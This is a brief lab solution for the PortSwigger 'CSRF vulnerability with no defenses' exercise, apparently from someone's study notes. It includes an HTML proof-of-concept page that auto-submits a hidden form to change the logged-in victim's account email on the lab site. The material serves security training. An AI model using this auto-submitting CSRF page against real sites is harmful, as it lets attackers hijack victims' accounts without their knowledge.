<details>
<summary>

### Apprentice [lab](https://portswigger.net/web-security/csrf/lab-no-defenses):<br>CSRF vulnerability with no defenses

</summary>

- Solution

    1. Identify a functionality that can be triggered `/change-email` looks vulnerable.
    2. Export request to [https://tools.nakanosec.com/csrf/](https://tools.nakanosec.com/csrf/).
        ```html
        <html>
            <body>
                <form method="POST" action="https://0af700fc04e3d9c18277cefb001400fb.web-security-academy.net/my-account/change-email">
                    <input type="hidden" name="email" value="meow@meow.meow"/>
                    <input type="submit" value="Submit">
                    <script>
                    document.forms[0].submit();
                    </script>
                </form>
            </body>
            <html>
        ```
        JavaScript is added to cause the *submit* button to be pressed automatically.

</details>
